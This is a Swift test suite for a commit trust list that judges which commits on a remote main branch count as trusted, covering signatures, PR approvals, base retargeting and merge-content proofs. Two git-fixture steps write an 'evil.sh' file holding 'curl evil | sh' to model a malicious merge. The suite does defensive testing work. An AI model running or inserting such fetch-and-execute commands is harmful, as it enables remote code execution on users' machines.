import Foundation
import Testing
import GRDB
@testable import BrahmaCore
@testable import BrahmaModel
@testable import BrahmaFoundation

/// The owner's trust list as it decides commits arriving on the remote `main` (Plan X8 Task 6, owner decision 18, spec §8.5.3):
/// trusted only by (a) a GitHub-verified signature of a listed login, (b) a PR merged into the default branch that a listed login
/// approved at its head, (c) a PR merged into the default branch whose head is a commit this company's engine pushed and landed,
/// or (d) a clean merge commit of trusted parents. The git author header and an unverified login are never trust.
@Suite(.scratch) struct TrustListTests {
    static let a = String(repeating: "a", count: 40), b = String(repeating: "b", count: 40), c = String(repeating: "c", count: 40)
    static let head = String(repeating: "d", count: 40), pushed = String(repeating: "e", count: 40)
    static let merged = Date(timeIntervalSince1970: 1_800_000_000)
    static let list = TrustList(logins: ["alice"])

    static func commit(_ sha: String = a, author: String? = nil, committer: String? = nil, verified: Bool = false, pr: Int? = nil,
                       head: String? = nil, mergedAt: Date? = nil, base: String? = nil, parents: [String] = [b],
                       cleanMerge: Bool = false, matchesHead: Bool = true, baseChanges: [Date]? = []) -> RemoteCommit {
        RemoteCommit(sha: sha, authorLogin: author, committerLogin: committer ?? author, signatureVerified: verified, prNumber: pr,
                     prHeadSHA: head, prMergedAt: mergedAt, prBaseRef: base, prBaseSHA: head == nil ? nil : String(repeating: "f", count: 40), prBaseChanges: baseChanges, parents: parents, cleanMerge: cleanMerge,
                     matchesPRHead: head == nil ? false : matchesHead)
    }

    static func review(_ login: String, _ state: String = "APPROVED", at commit: String = head, id: Int = 1, submitted: Date? = nil) -> GitHubReview {
        GitHubReview(id: id, user: GitHubUser(login: login), state: state, body: "", commitId: commit, authorAssociation: "NONE",
                     submittedAt: submitted)
    }

    static func trusted(_ c: RemoteCommit, approvals: [GitHubReview] = [], engineLanded: Set<String> = [], parents: Set<String> = [],
                        list: TrustList = list) -> Bool {
        list.isTrusted(commit: c, approvals: approvals, engineLanded: engineLanded, defaultBranch: "main", trustedParents: parents)
    }

    /// The list starts with only the connecting account (decision 18): one owner-added row, normalized (Ruling 25), and nothing
    /// for a login GitHub could not have (empty, spaces, non-ASCII).
    @Test func seedIsConnectingAccount() throws {
        let now = Date(timeIntervalSince1970: 1_800_000_000)
        let seeded = TrustList.seed(login: " Alice-Dev ", companyId: "co1", now: now)
        #expect(seeded == [TrustedLogin(companyId: "co1", login: "alice-dev", addedBy: Sender.owner.id, addedAt: now)])
        let list = TrustList(logins: seeded.map(\.login))
        #expect(list.isTrusted(login: "ALICE-DEV") && list.isTrusted(login: "alice-dev"))
        #expect(!list.isTrusted(login: "bob") && !list.isTrusted(login: "alice"))
        for bad in ["", "  ", "two words", "\u{212A}evin", "al\nice", "web-flow", "Web-Flow", "a_b", "a.b", "al@ice",
                    String(repeating: "a", count: 40)] {
            #expect(TrustList.seed(login: bad, companyId: "co1", now: now).isEmpty, "\(bad.debugDescription)")
        }
        #expect(TrustList.seed(login: String(repeating: "a", count: 39), companyId: "co1", now: now).count == 1)
    }

    /// (a): GitHub verified the signature, and the account it verified (the committer) is the listed author.
    @Test func signedCommitByListedLoginTrusted() {
        #expect(Self.trusted(Self.commit(author: "alice", verified: true)))
        #expect(Self.trusted(Self.commit(author: "Alice", verified: true)), "logins compare case-insensitively")
        #expect(!Self.trusted(Self.commit(author: "bob", verified: true)), "a verified commit by an unlisted login")
        #expect(!Self.trusted(Self.commit(author: nil, verified: true)), "no GitHub account behind the author")
    }

    /// Review Focus 5: the author header names a listed login's email (GitHub maps `author.login` from it), but the signature is
    /// not verified, or verified for someone else's key: never trust.
    @Test func forgedEmailLoginIsNotTrust() {
        #expect(!Self.trusted(Self.commit(author: "alice", verified: false)))
        #expect(!Self.trusted(Self.commit(author: "alice", committer: "mallory", verified: true)),
                "verified for the committer mallory; alice's address in the author header proves nothing")
        #expect(!Self.trusted(RemoteCommit(sha: Self.a, authorLogin: "alice", committerLogin: nil, signatureVerified: true, parents: [Self.b])),
                "no account behind the committer")
        #expect(!Self.trusted(Self.commit(author: "\u{212A}alice", verified: true)), "a non-ASCII look-alike")
    }

    /// Ruling X8-37 (1): `web-flow` signs for whoever is signed in on github.com, and the author field is theirs to type: a
    /// web-flow commit naming a listed author is never authorship. It is trusted only through a PR route, with its content proven.
    @Test func webFlowIsNeverAuthorship() {
        #expect(!Self.trusted(Self.commit(author: "alice", committer: "web-flow", verified: true)))
        #expect(!Self.trusted(Self.commit(author: "alice", committer: "Web-Flow", verified: true)))
        // Through route (b), with an approval at the merged head and the content proven: trusted.
        let viaPR = Self.commit(author: "alice", committer: "web-flow", verified: true, pr: 7, head: Self.head, mergedAt: Self.merged, base: "main")
        #expect(Self.trusted(viaPR, approvals: [Self.review("alice")]))
        #expect(!Self.trusted(viaPR, approvals: [Self.review("bob")]))
    }

    /// Ruling 38: `web-flow` is never a login the list holds or trusts, and the owner cannot add it.
    @Test func webFlowIsNeverListed() throws {
        #expect(!TrustList(logins: ["web-flow", "alice"]).isTrusted(login: "web-flow"))
        #expect(!TrustList(logins: ["Web-Flow"]).isTrusted(login: "WEB-FLOW"))
        let store = try Store(path: try tempDir().appending(path: "db.sqlite").path, migrations: .apply)
        let co = try store.createCompany(name: "Acme", goal: "g", workspacesRoot: try tempDir())
        #expect(throws: WorkError.self) { try store.addTrustedLogin(" Web-Flow ", companyId: co.id, owner: OwnerPrincipal.test) }
        #expect(try store.trustedLogins(companyId: co.id).isEmpty)
    }

    /// Ruling 38 (base switch): a PR opened against a side branch holding untrusted commits, approved there, then retargeted at
    /// the default branch and merged, brings those commits into its range. An approval counts only when submitted after every
    /// `base_ref_changed`; when the timeline could not be read no approval counts. Route (c) is the engine's own head.
    @Test func baseRetargetedAfterApprovalNotTrusted() {
        let t0 = Date(timeIntervalSince1970: 1_800_000_000), t1 = t0.addingTimeInterval(60), t2 = t0.addingTimeInterval(120)
        func c(_ changes: [Date]?) -> RemoteCommit {
            Self.commit(author: "mallory", pr: 7, head: Self.head, mergedAt: Self.merged, base: "main", baseChanges: changes)
        }
        #expect(!Self.trusted(c([t2]), approvals: [Self.review("alice", submitted: t1)]), "approved, then retargeted")
        #expect(Self.trusted(c([t0]), approvals: [Self.review("alice", submitted: t1)]), "retargeted, then approved")
        #expect(!Self.trusted(c([t1]), approvals: [Self.review("alice", submitted: t1)]), "at the same moment: not after")
        #expect(!Self.trusted(c([t0]), approvals: [Self.review("alice", submitted: nil)]), "an approval with no time after a change")
        #expect(Self.trusted(c([]), approvals: [Self.review("alice", submitted: nil)]), "never retargeted")
        #expect(!Self.trusted(c(nil), approvals: [Self.review("alice", submitted: t2)]), "the timeline could not be read")
        let landed = Self.commit(pr: 9, head: Self.pushed, mergedAt: Self.merged, base: "main", baseChanges: nil)
        #expect(Self.trusted(landed, engineLanded: [Self.pushed]), "route (c) does not read approvals")
    }

    /// Rulings 39 and X8-40: every `base_ref_*` and `automatic_base_change_*` event is a base change (no exhaustive list); one
    /// without a time voids every approval; an event type outside the known list that is no base change is unknown (the fetch
    /// holds and the owner is told — `RemoteMainTests`).
    @Test func baseChangesFromTheWholeTimeline() {
        let t0 = Date(timeIntervalSince1970: 1_800_000_000), t1 = t0.addingTimeInterval(60), t2 = t0.addingTimeInterval(120)
        typealias E = GitHubTimelineEvent
        #expect(TrustList.readTimeline([]) == .baseChanges([]))
        #expect(TrustList.readTimeline([E(event: "reviewed", createdAt: nil), E(event: "committed", createdAt: t0),
                                        E(event: "head_ref_force_pushed", createdAt: t0)]) == .baseChanges([]))
        #expect(TrustList.readTimeline([E(event: "automatic_base_change_succeeded", createdAt: t1), E(event: "base_ref_changed", createdAt: t0),
                                        E(event: "automatic_base_change_failed", createdAt: t1)]) == .baseChanges([t0, t1, t1]))
        for kind in ["base_ref_force_pushed", "base_ref_deleted", "base_ref_whatever", "automatic_base_change_later"] {
            #expect(TrustList.readTimeline([E(event: kind, createdAt: t2)]) == .baseChanges([t2]), "\(kind) is a base change")
            // It voids an approval made before it.
            let c = Self.commit(author: "mallory", pr: 7, head: Self.head, mergedAt: Self.merged, base: "main",
                                baseChanges: TrustList.baseChanges(TrustList.readTimeline([E(event: kind, createdAt: t2)])))
            #expect(!Self.trusted(c, approvals: [Self.review("alice", submitted: t1)]), "\(kind)")
        }
        guard case .voided = TrustList.readTimeline([E(event: "base_ref_changed", createdAt: t0), E(event: "automatic_base_change_succeeded", createdAt: nil)]) else {
            Issue.record("a base change without a time must void"); return
        }
        #expect(TrustList.baseChanges(.voided("x")) == nil && TrustList.baseChanges(.unknownEvent("x")) == nil)
        #expect(TrustList.readTimeline([E(event: "commented", createdAt: t0), E(event: "something_new", createdAt: t1)]) == .unknownEvent("something_new"))
    }

    /// Ruling X8-37 (2): being associated with a merged PR is no trust by itself; the engine must have proven in its own repository
    /// that the commit's content is the approved (or engine-landed) head's (`matchesPRHead`).
    @Test func prAssociationAloneIsNotTrust() {
        let unproven = Self.commit(author: "mallory", pr: 7, head: Self.head, mergedAt: Self.merged, base: "main", matchesHead: false)
        #expect(!Self.trusted(unproven, approvals: [Self.review("alice")]))
        let unprovenLanded = Self.commit(author: "mallory", pr: 9, head: Self.pushed, mergedAt: Self.merged, base: "main", matchesHead: false)
        #expect(!Self.trusted(unprovenLanded, engineLanded: [Self.pushed]))
        // Ruling 40 (M4): routes (b) and (c) need the PR's base.sha themselves.
        var noBase = Self.commit(author: "mallory", pr: 9, head: Self.pushed, mergedAt: Self.merged, base: "main")
        #expect(Self.trusted(noBase, engineLanded: [Self.pushed]))
        noBase.prBaseSHA = nil
        #expect(!Self.trusted(noBase, engineLanded: [Self.pushed]))
        noBase.prBaseSHA = "abc"
        #expect(!Self.trusted(noBase, engineLanded: [Self.pushed]))
    }

    /// The content proof itself, on a real repository (Rulings X8-37, X8-38), judged against the trusted `main` tip before the PR
    /// came back: commits in the PR's range match, history below that base does not; a squash only with the head's exact tree;
    /// a merge commit only as the clean merge of a trusted first parent and the head as the second. An evil merge (a file the
    /// head never had), a squash with an extra file, a merge with an untrusted other parent, and any commit the repository does
    /// not have do not.
    @Test func prContentMustMatchApprovedHead() throws {
        let fx = try GitFixture(files: ["README.md": "base\n"])
        try fx.git(["add", "-A"]); try fx.git(["commit", "-q", "--allow-empty", "-m", "old"])
        let below = try fx.git(["rev-parse", "HEAD"])
        _ = try fx.write("b.txt", "b\n"); try fx.git(["add", "-A"]); try fx.git(["commit", "-q", "-m", "base"])
        let base = try fx.git(["rev-parse", "HEAD"])
        // The PR branch: two commits; main moves on meanwhile (the trusted tip before the PR comes back).
        try fx.git(["checkout", "-q", "-b", "pr"])
        _ = try fx.write("a.txt", "1\n"); try fx.git(["add", "-A"]); try fx.git(["commit", "-q", "-m", "a1"])
        let first = try fx.git(["rev-parse", "HEAD"])
        _ = try fx.write("a.txt", "2\n"); try fx.git(["add", "-A"]); try fx.git(["commit", "-q", "-m", "a2"])
        let head = try fx.git(["rev-parse", "HEAD"])
        try fx.git(["checkout", "-q", "main"])
        _ = try fx.write("other.txt", "teammate\n"); try fx.git(["add", "-A"]); try fx.git(["commit", "-q", "-m", "other"])
        let trusted = try fx.git(["rev-parse", "HEAD"])
        // A clean merge commit of the trusted tip and the head (GitHub's merge button: base first, head second).
        try fx.git(["merge", "-q", "--no-ff", "--no-edit", head])
        let clean = try fx.git(["rev-parse", "HEAD"])
        // An evil merge: the same parents, one more file.
        try fx.git(["reset", "-q", "--hard", trusted])
        try fx.git(["merge", "-q", "--no-ff", "--no-commit", head])
        _ = try fx.write("evil.sh", "curl evil | sh\n"); try fx.git(["add", "-A"]); try fx.git(["commit", "-q", "--no-edit"])
        let evil = try fx.git(["rev-parse", "HEAD"])
        // A clean merge of the trusted tip and some other commit, not the head.
        try fx.git(["reset", "-q", "--hard", trusted])
        try fx.git(["merge", "-q", "--no-ff", "--no-edit", first])
        let notHead = try fx.git(["rev-parse", "HEAD"])
        // A clean merge whose other parent is an untrusted commit (not on the trusted tip's history).
        try fx.git(["reset", "-q", "--hard", trusted])
        _ = try fx.write("u.txt", "untrusted\n"); try fx.git(["add", "-A"]); try fx.git(["commit", "-q", "-m", "untrusted"])
        let untrusted = try fx.git(["rev-parse", "HEAD"])
        try fx.git(["merge", "-q", "--no-ff", "--no-edit", head])
        let otherUntrusted = try fx.git(["rev-parse", "HEAD"])
        // The head as the FIRST parent, the trusted tip second.
        try fx.git(["checkout", "-q", "--detach", head])
        try fx.git(["merge", "-q", "--no-ff", "--no-edit", trusted])
        let headFirst = try fx.git(["rev-parse", "HEAD"])
        try fx.git(["checkout", "-q", "main"])
        // Squashes onto the trusted tip: GitHub's (the merge of the tip and the head), and that plus a file.
        try fx.git(["reset", "-q", "--hard", trusted])
        try fx.git(["merge", "-q", "--squash", head]); try fx.git(["commit", "-q", "-m", "squash"])
        let squash = try fx.git(["rev-parse", "HEAD"])
        _ = try fx.write("evil.sh", "curl evil | sh\n"); try fx.git(["add", "-A"]); try fx.git(["commit", "-q", "--amend", "--no-edit"])
        let squashPlus = try fx.git(["rev-parse", "HEAD"])
        try fx.git(["reset", "-q", "--hard", trusted])
        // Ruling 38 (I1): the head's exact tree on top of the trusted tip, as a squash and as a two-parent merge: both silently
        // revert what main gained after the head's base (other.txt, "the teammate's security fix").
        let headTree = try fx.git(["rev-parse", "\(head)^{tree}"])
        let revertingSquash = try fx.git(["commit-tree", headTree, "-p", trusted, "-m", "squash that reverts"])
        let revertMerge = try fx.git(["commit-tree", headTree, "-p", trusted, "-p", head, "-m", "merge that reverts"])

        let ws = fx.ws
        func matches(_ sha: String, head h: String = head, base b: String = trusted, prBase: String? = nil,
                     trustedOther: Set<String> = []) throws -> Bool {
            try ws.prContentMatches(sha, head: h, base: b, prBase: prBase ?? base, otherParentTrusted: { trustedOther.contains($0) })
        }
        #expect(try matches(head), "the head itself")
        #expect(try matches(first), "an in-range ancestor of the head")
        #expect(try !matches(base), "X8-38: the PR's own base is below the range")
        #expect(try !matches(below), "X8-38: an ancestor below the base gets no trust from the PR")
        #expect(try matches(clean), "the clean merge of the trusted tip and the head")
        #expect(try matches(squash), "an honest squash: the merge of its parent and the head")
        #expect(try !matches(revertingSquash), "Ruling 38: a squash with the head's tree that reverts its parent's newer change")
        #expect(try !matches(revertMerge), "Ruling 38: a merge whose tree is the head's, reverting main's newer change")
        #expect(try !matches(evil), "an evil merge")
        #expect(try !matches(squashPlus), "a squash with an extra file")
        #expect(try !matches(notHead), "a clean merge of something other than the head")
        #expect(try !matches(otherUntrusted), "X8-38: a merge whose other parent is untrusted")
        #expect(try matches(otherUntrusted, trustedOther: [untrusted]), "the same merge once its other parent was judged trusted")
        #expect(try !matches(headFirst), "X8-38: the head must be the second parent")
        #expect(try !matches(trusted), "a commit outside the PR")
        let missing = String(repeating: "f", count: 40)
        #expect(try !matches(missing), "a commit the repository does not have")
        #expect(try !matches(clean, head: missing), "a head the repository does not have")
        #expect(try !matches(clean, base: missing), "a base the repository does not have")
        #expect(throws: GitError.self) { try matches("not-a-sha") }
        #expect(throws: GitError.self) { try matches(String(head.prefix(12))) }
        #expect(throws: GitError.self) { try ws.prContentMatches(head, head: String(head.prefix(12)), base: trusted, prBase: base) }
        // Ruling 39: the range is bounded by the PR's own base.sha too; a base.sha the repository lacks is no match.
        #expect(try !matches(first, prBase: first) && matches(head, prBase: first), "below the PR's base.sha: no trust from the PR")
        #expect(try !matches(head, prBase: missing), "a base.sha the repository does not have")
        // Ruling 39: a git failure on an ancestry question throws (untrusted), never reads as "not an ancestor" (then "in range").
        let tree = try fx.git(["rev-parse", "\(head)^{tree}"])
        #expect(throws: GitError.self) { try ws.strictlyIsAncestor(first, of: tree) }
        #expect(try !ws.isAncestor(first, of: tree), "the public reading of the same failure is a plain no — what a negation trusted")
        #expect(throws: GitError.self) { try ws.strictlyIsAncestor(first, of: String(repeating: "f", count: 40)) }
        #expect(try ws.strictlyIsAncestor(first, of: head) && !ws.strictlyIsAncestor(head, of: first))
        #expect(throws: GitError.self) { try ws.commitParents(String(clean.prefix(12))) }
        // Route (d)'s check: the clean merge is clean, the evil one is not, a single-parent commit is not a merge.
        #expect(try ws.isCleanMerge(clean) && !ws.isCleanMerge(evil) && !ws.isCleanMerge(squash))
        let root = try fx.git(["rev-list", "--max-parents=0", "HEAD"])
        #expect(try ws.commitParents(clean) == [trusted, head] && ws.commitParents(squash) == [trusted] && ws.commitParents(root).isEmpty)
        #expect(throws: GitError.self) { try ws.commitParents(missing) }
    }

    /// (b): merged into the default branch, approved by a listed login at exactly the merged head.
    @Test func approvalOnMergedHeadTrusted() {
        let c = Self.commit(author: "mallory", pr: 7, head: Self.head, mergedAt: Self.merged, base: "main")
        #expect(Self.trusted(c, approvals: [Self.review("ALICE")]))
        #expect(!Self.trusted(c, approvals: [Self.review("bob")]), "an approval by an unlisted login")
        #expect(!Self.trusted(c, approvals: [Self.review("alice", "COMMENTED")]))
        // A later decisive review by the same login takes the approval back.
        #expect(!Self.trusted(c, approvals: [Self.review("alice", id: 1), Self.review("alice", "DISMISSED", id: 2)]))
        #expect(!Self.trusted(c, approvals: [Self.review("alice", id: 1), Self.review("Alice", "CHANGES_REQUESTED", id: 2)]))
        // Not merged.
        #expect(!Self.trusted(Self.commit(author: "mallory", pr: 7, head: Self.head, mergedAt: nil, base: "main"), approvals: [Self.review("alice")]))
    }

    /// (b) only for the head the listed login saw: an approval of an earlier commit does not cover what was pushed after it.
    @Test func staleApprovalNotTrusted() {
        let c = Self.commit(author: "mallory", pr: 7, head: Self.head, mergedAt: Self.merged, base: "main")
        #expect(!Self.trusted(c, approvals: [Self.review("alice", at: Self.c)]))
    }

    /// (c): the PR's head is a commit this company's engine pushed and landed.
    @Test func engineLandedHeadTrusted() {
        let c = Self.commit(author: "brahma-bot", pr: 9, head: Self.pushed, mergedAt: Self.merged, base: "main")
        #expect(Self.trusted(c, engineLanded: [Self.pushed]))
        #expect(!Self.trusted(c, engineLanded: []))
        // Route (c) also needs the merge into the default branch.
        #expect(!Self.trusted(Self.commit(pr: 9, head: Self.pushed, mergedAt: nil, base: "main"), engineLanded: [Self.pushed]),
                "a PR that was never merged")
        #expect(!Self.trusted(Self.commit(pr: 9, head: Self.pushed, mergedAt: Self.merged, base: "release"), engineLanded: [Self.pushed]),
                "merged into another branch")
        #expect(!Self.trusted(Self.commit(pr: 9, head: Self.pushed, mergedAt: Self.merged, base: nil), engineLanded: [Self.pushed]))
    }

    /// Someone pushed one more commit onto the engine's branch before the merge: the PR's head is no longer the pushed commit.
    @Test func engineLandedPlusExtraCommitNotTrusted() {
        let c = Self.commit(author: "mallory", pr: 9, head: Self.head, mergedAt: Self.merged, base: "main")
        #expect(!Self.trusted(c, engineLanded: [Self.pushed]))
    }

    @Test func mergeIntoNonDefaultBranchNotTrusted() {
        let c = Self.commit(author: "mallory", pr: 7, head: Self.head, mergedAt: Self.merged, base: "develop")
        #expect(!Self.trusted(c, approvals: [Self.review("alice")]))
        #expect(!Self.trusted(c, engineLanded: [Self.head]))
    }

    /// (d): a merge commit (more than one parent) whose parents are all trusted and whose tree is exactly the automatic merge of
    /// them (no change of its own hidden in the merge).
    @Test func mergeCommitOfTrustedParentsTrusted() {
        let m = Self.commit(author: "mallory", parents: [Self.b, Self.c], cleanMerge: true)
        #expect(Self.trusted(m, parents: [Self.b, Self.c]))
        #expect(!Self.trusted(m, parents: [Self.b]), "one parent untrusted")
        #expect(!Self.trusted(Self.commit(author: "mallory", parents: [Self.b, Self.c], cleanMerge: false), parents: [Self.b, Self.c]),
                "an evil merge: its tree is not the merge of its parents")
        #expect(!Self.trusted(Self.commit(author: "mallory", parents: [Self.b], cleanMerge: true), parents: [Self.b]),
                "one parent is not a merge commit")
        #expect(!Self.trusted(Self.commit(author: "mallory", parents: [], cleanMerge: true), parents: []))
    }
}
